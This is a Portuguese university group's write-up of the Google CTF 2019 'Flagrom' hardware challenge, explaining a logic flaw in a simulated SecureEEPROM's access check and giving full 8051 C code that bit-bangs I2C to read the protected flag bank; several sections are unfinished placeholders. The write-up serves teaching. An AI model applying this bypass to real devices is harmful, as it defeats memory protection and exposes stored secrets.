# Google CTF 2019 - Flagrom (Hardware)

Write-up e reprodução do desafio **Flagrom**, categoria Hardware do Google CTF 2019, desenvolvido como avaliação (E5) da disciplina **Segurança Cibernética (CCO-04.2.01)**, PPGCC, UFSCar.

## Membros do grupo
- Bruno Camargo Ribeiro
- Bruno Hiroki Nagao Anhaia
- Cilene Renata Real
- Emerson Hermann Lira dos Santos
- Gabriel Alves Moreira
- Jonathan Choy Rivera
- Stephanie Maria Braga
- Thayná Marostica Machado da Silva
---

## Introdução

O avanço da tecnologia e a crescente utilização de dispositivos eletrônicos conectados tornam a segurança de hardware um aspecto fundamental da segurança da informação. Microcontroladores, memórias e interfaces de comunicação são componentes presentes em diversos sistemas computacionais e podem armazenar informações confidenciais que precisam ser protegidas contra acessos não autorizados.

Nesse contexto, o desafio Google CTF 2019 – Flagrom, da categoria Hardware, apresenta uma situação prática de exploração de vulnerabilidade em um dispositivo de memória **EEPROM** protegido. O cenário utiliza um microcontrolador Intel 8051 conectado a uma memória denominada **SecureEEPROM**, responsável por armazenar uma informação secreta (flag).

O desafio consiste em analisar o funcionamento do firmware e a implementação do dispositivo de memória, identificando possíveis falhas no mecanismo de proteção. A partir dessa análise, o participante deve desenvolver uma estratégia capaz de contornar as restrições de acesso e recuperar a informação armazenada.

A atividade permite compreender como falhas na implementação de mecanismos de segurança em hardware podem comprometer a confidencialidade dos dados, mesmo quando existem controles específicos para impedir acessos não autorizados.

---

## 1. Identificação do desafio e objetivo

Nome: Google CTF 2019 – Flagrom.
Competição:Google Capture The Flag (CTF) 2019 – Qualificatórias.
Categoria: Hardware.
Área de conhecimento: Segurança da informação, segurança de hardware, engenharia reversa e arquitetura de computadores.

**Tecnologias envolvidas:**
- Microcontrolador Intel 8051.
- Memória SecureEEPROM.
- Protocolo de comunicação I²C.
- Linguagem de programação C.
- Linguagem de descrição de hardware SystemVerilog.
- Simulação de hardware e análise de firmware.

**Objetivo do desafio:**

Identificar e explorar uma vulnerabilidade no mecanismo de proteção da memória SecureEEPROM, de modo a contornar o bloqueio aplicado à região que contém a flag e recuperar seu conteúdo.

Para isso, o participante recebe arquivos que permitem analisar o funcionamento do sistema, incluindo o código-fonte do firmware, sua versão compilada, o código de descrição da memória em SystemVerilog e um executável responsável pela simulação do ambiente.

O principal objetivo técnico é demonstrar que a implementação do mecanismo de controle de acesso apresenta uma falha lógica que pode ser explorada por meio da manipulação direta da comunicação I²C.

---

## 2. Conceitos Teóricos:

Para compreender e resolver o desafio Flagrom, é necessário conhecer alguns conceitos relacionados à arquitetura de computadores, memória, comunicação entre dispositivos e segurança de hardware.

**2.1. Microcontrolador Intel 8051:**

O Intel 8051 é uma arquitetura clássica de microcontrolador utilizada em sistemas embarcados. Um microcontrolador integra componentes necessários à execução de programas, como unidade de processamento, memória e interfaces de entrada e saída.

No desafio, o 8051 é responsável por executar o firmware e o código fornecido pelo participante, além de realizar a comunicação com a memória **SecureEEPROM**.

**2.2. Memória EEPROM:**

**EEPROM** significa **Electrically Erasable Programmable Read-Only Memory**. É um tipo de memória não volátil que permite armazenar informações mesmo quando o equipamento está desligado.

No desafio, a memória possui capacidade de 256 bytes, organizados em quatro bancos de 64 bytes cada. A flag é armazenada no segundo banco, a partir do endereço 64.

O firmware aplica um mecanismo de proteção a esse banco, impedindo que seu conteúdo seja acessado pelas operações convencionais de leitura.

**2.3. SecureEEPROM e controle de acesso:**

A **SecureEEPROM** é uma memória simulada que implementa mecanismos de proteção para restringir o acesso a determinadas regiões de armazenamento.

Nesse desafio, a proteção é realizada por meio de indicadores (bits) associados aos bancos de memória. Quando um banco é protegido, o dispositivo deve impedir operações de leitura e escrita não autorizadas.

O aspecto relevante é que a implementação dessa proteção apresenta uma inconsistência na verificação dos endereços durante operações consecutivas de leitura e escrita. Essa falha permite explorar uma situação em que a memória aceita uma operação que deveria ser bloqueada.

**2.4. Protocolo I²C:**

O **I²C (Inter-Integrated Circuit)** é um protocolo de comunicação serial utilizado para conectar componentes eletrônicos, como microcontroladores, sensores e memórias.

A comunicação utiliza duas linhas principais:
- **SCL (Serial Clock)**: responsável pelo sinal de sincronização.
- **SDA (Serial Data**): responsável pela transmissão e recepção dos dados.
No Flagrom, o protocolo I²C é utilizado para estabelecer a comunicação entre o microcontrolador 8051 e a memória SecureEEPROM.

O conhecimento desse protocolo é essencial porque a exploração depende da manipulação direta dos sinais de comunicação, permitindo executar operações que não são realizadas adequadamente pelo controlador convencional.

**2.5. GPIO e manipulação direta dos sinais:**

**GPIO (General Purpose Input/Output)** são portas de entrada e saída de uso geral que permitem controlar ou monitorar sinais elétricos.

No desafio, existem registradores que permitem manipular diretamente as linhas SCL e SDA. Isso possibilita implementar manualmente a comunicação I²C, técnica conhecida como bit-banging.

O **bit-banging** consiste em controlar os sinais de comunicação por meio de instruções de software, reproduzindo manualmente os níveis lógicos e as sequências necessárias para transmitir e receber dados.

Essa possibilidade é importante porque permite contornar algumas limitações do controlador I²C convencional e explorar o comportamento interno da memória.

**2.6. SystemVerilog e máquina de estados:**

**SystemVerilog** é uma linguagem utilizada para descrever, simular e verificar circuitos digitais.

No desafio, o arquivo seeprom.sv apresenta a implementação da **SecureEEPROM** por meio de uma máquina de estados finitos (Finite State Machine – FSM).

Essa máquina controla as etapas da comunicação, como:
- **I2C_IDLE**: estado de espera.
- **I2C_START**: identificação do início da comunicação.
- **I2C_LOAD_CONTROL**: recebimento do comando de controle.
- **I2C_LOAD_ADDRESS**: recebimento do endereço da memória.
- **I2C_READ**: operação de leitura.
- **I2C_WRITE**: operação de escrita.
A análise dessa implementação permite identificar como os comandos são processados e em quais condições o dispositivo permite ou bloqueia o acesso aos dados.

**2.7. Engenharia reversa e exploração de vulnerabilidades:**

Engenharia reversa é o processo de analisar um sistema, programa ou dispositivo para compreender seu funcionamento interno, especialmente quando não se dispõe de toda a documentação de projeto.

No Flagrom, essa análise envolve examinar o firmware em C, a descrição de hardware em SystemVerilog e o funcionamento do simulador.

A exploração da vulnerabilidade ocorre porque a verificação de segurança durante a leitura compara o estado de proteção do endereço atual com o do próximo endereço, em vez de verificar adequadamente se o acesso à região atual está autorizado.

Dessa forma, ao manipular a sequência de comunicação e o estado interno da memória, é possível contornar a restrição de leitura.

**2.8. Conceito de vulnerabilidade lógica:**

Uma vulnerabilidade lógica ocorre quando um sistema implementa incorretamente suas regras de funcionamento ou validação, permitindo que determinadas operações sejam executadas de maneira diferente da prevista.

No desafio, a falha não está necessariamente na ausência de um mecanismo de proteção, mas na maneira como esse mecanismo foi implementado.

Isso demonstra que a existência de controles de segurança não garante, por si só, a proteção efetiva das informações armazenadas.

---

## 3. Tema e justificativa acadêmica

O desafio Google CTF 2019 – Flagrom foi escolhido por abordar um problema relevante na área de segurança da informação: a possibilidade de comprometer a confidencialidade de dados armazenados em dispositivos de hardware devido a falhas na implementação de mecanismos de proteção.

Sua relevância acadêmica está relacionada à integração de diferentes áreas da computação, especialmente arquitetura de computadores, sistemas embarcados, programação de baixo nível, protocolos de comunicação e segurança de hardware.

O desafio demonstra que mecanismos de controle de acesso podem apresentar vulnerabilidades mesmo quando foram projetados para impedir operações não autorizadas. Nesse caso, a falha está associada à lógica de validação dos endereços da memória SecureEEPROM, permitindo que operações de leitura ultrapassem as restrições inicialmente estabelecidas.

Além disso, a atividade proporciona uma aplicação prática de conceitos teóricos, pois exige que o participante compreenda o funcionamento do microcontrolador Intel 8051, analise o protocolo I²C e interprete uma implementação de hardware descrita em SystemVerilog.

Do ponto de vista acadêmico, o estudo contribui para o desenvolvimento de habilidades de análise crítica, investigação técnica, engenharia reversa e identificação de vulnerabilidades. Também permite compreender a importância da validação adequada de operações e da implementação correta de mecanismos de segurança em sistemas computacionais.

Portanto, o desafio é relevante para o estudo de segurança de hardware, pois evidencia como uma falha aparentemente específica na lógica de um dispositivo pode comprometer a proteção de informações confidenciais.

---

## 4. Ambiente de reprodução

Recebemos **firmware.c**, um programa executado em um emulador Intel 8051, e **seeprom.sv**, um código-fonte **SystemVerilog** responsável por gerenciar a chamada **SecureEEPROM**. Após a execução do firmware, o emulador passa a executar o código de usuário fornecido pelo atacante.

Em condições normais, o firmware/código do usuário estabelecia comunicação com a **EEPROM** por meio do protocolo **I2C**. 

Esse protocolo segue as etapas descritas abaixo (observe que os detalhes da implementação do emulador foram desconsiderados):
1. O código do usuário configura os dados necessários na região **XDATA**, no endereço **0xfe00**, com tamanho de **0x10 bytes**.
2. O código do usuário configura o sinalizador **I2C_STATE** como 1, localizado na região **SFR**, no endereço **0xfc**, com tamanho de 1 byte.
3. O código do usuário aguarda até que o valor de **I2C_STATE** seja alterado para 0. Nesse instante, a EEPROM realiza a leitura/gravação dos dados conforme a solicitação do código do usuário.
4. O código do usuário obtém os dados da mesma região **XDATA**.

Entretanto, temos acesso direto às portas **GPIO RAW_I2C_SCL e RAW_I2C_SDA**, utilizadas internamente pelo protocolo **I2C** e localizadas na região **SFR**, nos endereços **0xfa e 0xfb**, respectivamente. Esse acesso possibilita estabelecer comunicação direta com a EEPROM.

A **EEPROM** organiza seus 256 bytes de dados em 4 bancos, indexados de 0 a 3, cada um contendo 64 bytes de dados. 
O banco 1 armazena os dados de sinalização e possui seu bit de segurança ativado. 
O código SystemVerilog da EEPROM contém uma vulnerabilidade durante operações consecutivas de leitura/escrita, pois verifica somente se o estado de segurança do endereço atual é igual ao do endereço seguinte, sem verificar se o endereço é realmente seguro ou não. 
Essa vulnerabilidade não representa um problema significativo quando utilizamos exclusivamente o protocolo I2C conforme especificado. 

Entretanto, como temos acesso direto às portas GPIO, podemos explorar essa falha seguindo as etapas apresentadas a seguir (utilizando enum i2c_state, sem o ACK):

1. I2C_START-> I2C_LOAD_CONTROL (SEEPROM_I2C_ADDR_MEMORY | 0)-> I2C_LOAD_ADDRESS (63)conjuntosi2c_address_valid <= 1
2. I2C_START-> I2C_LOAD_CONTROL (SEEPROM_I2C_ADDR_SECURE | 0b0001)define o banco 0 como seguro
3. I2C_START-> I2C_LOAD_CONTROL (SEEPROM_I2C_ADDR_MEMORY | 1)-> I2C_READonde a leitura é bem-sucedida desde i2c_address_valid == 1, e prossegue para leitura contínua desdei2c_address_secure == i2c_next_address_secure
4. Sinalizador de recebimento e impressão, byte a byte

Abaixo, apresentamos a análise de como o código do usuário pode interagir com a **EEPROM** usando as portas **SCL/SDA** brutas:

send_start:
    scl = 0
    sda = 1
    scl = 1
    sda = 0

recv_ack:
    scl = 0
    scl = 1
    return sda (0 == ACK, 1 == NACK)

send_byte:
for i in [0, 7]:
    scl = 0
    sda = (i'th bit from MSB)
    scl = 1

recv_byte:
for i in [0, 7]:
    scl = 0
    scl = 1
    (i'th bit from MSB) = sda

send_stop:
    scl = 0
    sda = 0
    scl = 1
    sda = 1

**Para que o usuário consiga explorar ele executa o código:**

__sfr __at(0xff) POWEROFF;
__sfr __at(0xfd) CHAROUT;

__sfr __at(0xfa) RAW_I2C_SCL;
__sfr __at(0xfb) RAW_I2C_SDA;

const SEEPROM_I2C_ADDR_MEMORY = 0b10100000;
const SEEPROM_I2C_ADDR_SECURE = 0b01010000;

void print(const char *str)
{
    while (*str)
    {
        CHAROUT = *str++;
    }
}

void send_start()
{
    RAW_I2C_SCL = 0;
    RAW_I2C_SDA = 1;
    RAW_I2C_SCL = 1;
    RAW_I2C_SDA = 0;
}

void send_stop()
{
    RAW_I2C_SCL = 0;
    RAW_I2C_SDA = 0;
    RAW_I2C_SCL = 1;
    RAW_I2C_SDA = 1;
}

void recv_ack()
{
    RAW_I2C_SCL = 0;
    RAW_I2C_SCL = 1;
    if (RAW_I2C_SDA)
        print("NACK!!\n");
}

void send_byte(unsigned char byte)
{
    unsigned char i;
    for (i = 0; i <= 7; i++)
    {
        RAW_I2C_SCL = 0;
        RAW_I2C_SDA = ((byte >> (7 - i)) & 1) != 0;
        RAW_I2C_SCL = 1;
    }
}

unsigned char recv_byte()
{
    unsigned char byte = 0, i;
    for (i = 0; i <= 7; i++)
    {
        RAW_I2C_SCL = 0;
        RAW_I2C_SCL = 1;
        byte = (2 * byte) | RAW_I2C_SDA;
    }
    return byte;
}

void main(void)
{
    unsigned char i;

    send_start();
    send_byte(SEEPROM_I2C_ADDR_MEMORY | 0);
    recv_ack();
    send_byte(63);  // end of bank 0, just before bank 1 (flag)
    recv_ack();  // i2c_address_valid <= 1

    send_start();
    send_byte(SEEPROM_I2C_ADDR_SECURE | 0b0001);  // secure bank 0
    recv_ack();

    send_start();
    send_byte(SEEPROM_I2C_ADDR_MEMORY | 1);

    for (i = 0; i <= 63; i++)
    {
        recv_ack();
        CHAROUT = recv_byte();
    }

    send_stop();

    POWEROFF = 1;
}

---

## 5. Estrutura do repositório

xxx

---

## 6. Contribuições próprias do grupo

As principais contribuições do grupo foram:

---

## 7. Materiais públicos e referências

https://github.com/google/google-ctf/tree/main/2019/quals/hardware-flagrom
https://sasdf.github.io/ctf/writeup/2019/google/hardware/flagrom/
https://github.com/leesh3288/CTF/blob/master/2019/GoogleCTF_Quals/flagrom/flagrom_writeup.md
https://github.com/DaniloNC/google-ctf-2019/tree/master/flagrom

---

## 8. Apresentação em slides

xxx

## 9. Apresentação da parte prática

xxx





